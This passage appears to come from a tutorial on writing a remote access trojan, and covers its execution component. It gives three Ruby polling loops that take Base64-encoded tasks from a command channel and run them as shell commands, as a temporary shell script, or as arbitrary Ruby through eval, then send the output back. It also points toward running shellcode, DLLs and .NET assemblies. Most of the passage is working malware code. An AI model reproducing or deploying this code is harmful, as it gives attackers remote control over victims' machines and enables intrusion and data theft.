## Execution
The last key component of a RAT is defining an execution strategy. The most basic execution strategy is to simply treat our task as command line instructions and execute them using cmd.exe, bash, etc:

Basic Execution:
```ruby
@interval = 5
@channel = Channel.new()
#create an infinite loop
while true
  task = @channel.get_task()
  if (task != '') then
    task_id = task.split(':')[0]
    task = task.split(':')[1]
    output = `#{Base64.decode64(task)}`.strip!
    @channel.task_io("#{task_id}:#{Base64.encode64(output)}") 
  end
  sleep @interval
end
```

We could also extend this example to treat new tasks as a set of commands to be written to a script file and executed:
```ruby
@interval = 5
@channel = Channel.new()
#create an infinite loop
while true
  task = @channel.get_task()
  if (task != '') then
    task_id = task.split(':')[0]
    task = task.split(':')[1]
    tmp_file = File.new("tmp.sh", "w")
    tmp_file.puts(Base64.decode64(task))
    tmp_file.close()
    #Execute the task as a command using Ruby's "backtick" syntax
    `chmod +x tmp.sh`
    output = `./tmp.sh`.strip!
    `rm tmp.sh`
    @channel.task_io("#{task_id}:#{Base64.encode64(output)}")
  end
  sleep @interval
end
```

Or, even better, if we want to execute tasks as arbitrary Ruby code:
```ruby
@interval = 5
@channel = Channel.new()
#create an infinite loop
while true
  task = @channel.get_task()
  if (task != '') then
    task_id = task.split(':')[0]
    task = task.split(':')[1]
    output = eval(Base64.decode64(task)).to_s
    @channel.task_io("#{task_id}:#{Base64.encode64(output)}")
  end
  sleep @interval
end
```

We could also write execution loops that treat new tasks as executable files to be written to disk and run, shellcode to excute in memory, script blocks, .NET assemblies, DLLs, etc. 